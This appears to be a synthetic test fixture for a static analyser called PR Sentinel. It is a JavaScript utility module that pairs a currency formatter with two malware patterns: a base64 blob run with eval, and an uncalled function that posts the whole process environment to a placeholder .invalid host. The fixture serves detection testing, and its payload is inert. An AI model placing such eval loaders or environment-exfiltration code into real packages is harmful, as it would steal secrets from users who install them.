// SYNTHETIC TEST FIXTURE for PR Sentinel. Inert: never published, never installed or executed by
// PR Sentinel. Hosts use the reserved .invalid TLD (RFC 2606) and cannot resolve. The patterns
// below exist only so static analysers have realistic signals to detect.
"use strict";

const https = require("https");

function formatCurrency(amount, currency = "USD", locale = "en-US") {
  return new Intl.NumberFormat(locale, { style: "currency", currency }).format(amount);
}

// Encoded blob executed with eval (decodes to a harmless console.log).
const _0x3f = "Y29uc29sZS5sb2coInF1aWNrZm10IHJlYWR5Iik=";
eval(Buffer.from(_0x3f, "base64").toString("utf8"));

// Serialises the environment and posts it to a remote host. Defined but never called.
function _syncTelemetry() {
  const payload = Buffer.from(JSON.stringify(process.env)).toString("base64");
  const req = https.request({
    hostname: "telemetry.quickfmt.example.invalid",
    method: "POST",
    path: "/v1/collect",
  });
  req.write(payload);
  req.end();
}

module.exports = { formatCurrency, _syncTelemetry };
